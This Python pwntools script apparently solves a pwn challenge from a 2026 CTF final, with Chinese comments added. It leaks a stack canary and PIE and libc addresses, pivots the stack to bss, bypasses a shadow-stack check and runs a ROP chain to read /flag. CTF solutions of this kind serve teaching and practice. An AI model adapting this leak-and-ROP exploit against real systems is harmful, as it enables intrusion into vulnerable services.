#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
game —— 第三届「长城杯」网数智安全大赛（防护赛）总决赛（2026-04-28 福州）

来源：先知社区 自然《2026长城杯决赛game题解》2026-05-06
      https://xz.aliyun.com/news/92087

原样保留作者 exp，仅补注释。运行前把 ./game 与 ./libc.so.6 放到同目录。
"""

from pwn import *

context(os='linux', arch='amd64', log_level='debug')
context.terminal = ['tmux', 'splitw', '-l', '100']

file  = "./game"
io    = process(file)
elf   = ELF(file)
libc  = ELF("./libc.so.6")


def dbg():
    # 作者留的若干断点，按需取消注释
    # gdb.attach(io, "b *$rebase(0x14C8)")
    # gdb.attach(io, "b *$rebase(0x1C6B)")
    # gdb.attach(io, "b *$rebase(0x1CAD)")
    gdb.attach(io, "b *$rebase(0x2112)")
    # gdb.attach(io, "b *$rebase(0x1902)")
    # pause()


sl = lambda x: io.sendline(x)
s  = lambda x: io.send(x)
sa = lambda x, y: io.sendlineafter(x, y)
rf = lambda: u64(io.recvuntil(b'\x7f')[-6:].ljust(8, b'\0'))
rt = lambda x: io.recvuntil(x if isinstance(x, bytes) else x.encode())
ru = lambda x: u64(io.recv(x).ljust(8, b'\x00'))
ri = lambda x: int(io.recv(x), 16)
it = lambda: io.interactive()
sp = lambda: sleep(1.5)


def pwn1():
    # dbg()

    # ---------- 阶段 0：进 draft 菜单 ----------
    rt(b'>')
    s(b'0X04p-2')        # strtod("0X04p-2") == 1.0，选菜单项 1
    s(b'\n')

    # ---------- 阶段 1：泄 canary + pie ----------
    rt("Draft size: ")
    sl(b'0X04p-2')       # size = 1（先占位，下一次再放大）
    rt("Write your draft:\n")
    s(b'a')
    rt("Preview bytes: ")
    sl(b'0X60p-1')       # preview = 48，越过 s[24] 读到 canary 与返回地址
    rt("Archive preview:\n")

    data = io.recv(8)
    print(data)
    data = io.recv(8)
    print(data)
    canary = io.recv(8)
    print(canary)
    canary = u64(io.recv(8))
    print(hex(canary))

    rt(b'\x00' * 8)
    pie = ru(6) - 0x21bd          # 返回地址低 6 字节 - 0x21bd = PIE 基址
    print(hex(pie))
    rt("\nThe scribes seal the draft.")

    # ---------- 阶段 2：栈迁移到 bss，泄 libc ----------
    bss  = elf.bss() + pie
    vuln = pie + 0x1F8D           # 回到 draft 函数
    gdb.attach(io)

    rt(b'>')
    s(b'0X04p-2')
    s(b'\n')

    rt("Draft size: ")
    sl(b'0X74p1')                 # size = 232 <= 0xE8
    rt("Write your draft:\n")

    pay  = b'a' * 0x18 + flat(canary, bss + 0x200, pie + 0x1140, pie + 0x1A24, 0, vuln)
    pay  = pay.ljust(0xe8, b'\0')
    s(pay)

    rt("Preview bytes: ")
    sl(b'0')
    rt("Archive preview:\n")
    rt("the draft.\n")

    lib = ru(6) - 0x1b28c0
    libc.address = lib
    print("libc:", hex(lib))

    # ---------- 阶段 3：ORW 读 /flag ----------
    rax         = libc.address + 0x00000000000dd237
    rdi         = libc.address + 0x000000000010f78b
    rsi         = libc.address + 0x0000000000110a7d
    rbx         = libc.address + 0x00000000000586e4
    mov_rdx_rbx = libc.address + 0x00000000000b0153
    syscall     = libc.address + 0x0000000000098fb6
    rsp         = libc.address + 0x000000000003c068

    rt("Draft size: ")
    sl(b'0X74p1')
    rt("Write your draft:\n")

    # 返回地址写成 0x7f0000000000，过影子栈 _cyg_profile_func_exit 的检查
    pay  = b'a' * 0x18 + flat(canary, 0x7f0000000000)
    pay += flat(rax, 0, rsi, bss, rbx, 0x200, mov_rdx_rbx, 0, 0, 0, syscall, rsp, bss + 8)
    pay  = pay.ljust(0xe8, b'\0')
    s(pay)

    rt("Preview bytes: ")
    sl(b'0')
    rt("Archive preview:\n")

    flag_addr  = bss
    store_addr = bss + 0x400
    # open("/flag", 0)
    pay  = flat(rax, 2, rdi, flag_addr, rsi, 0, syscall)
    # read(3, bss+0x400, 0x30)
    pay += flat(rax, 0, rdi, 3, rsi, store_addr, rbx, 0x30, mov_rdx_rbx, 0, 0, 0, syscall)
    # write(1, bss+0x400, ...)
    pay += flat(rax, 1, rdi, 1, rsi, store_addr, syscall)
    s(b'/flag\0\0\0' + pay)


if __name__ == "__main__":
    pwn1()
    it()
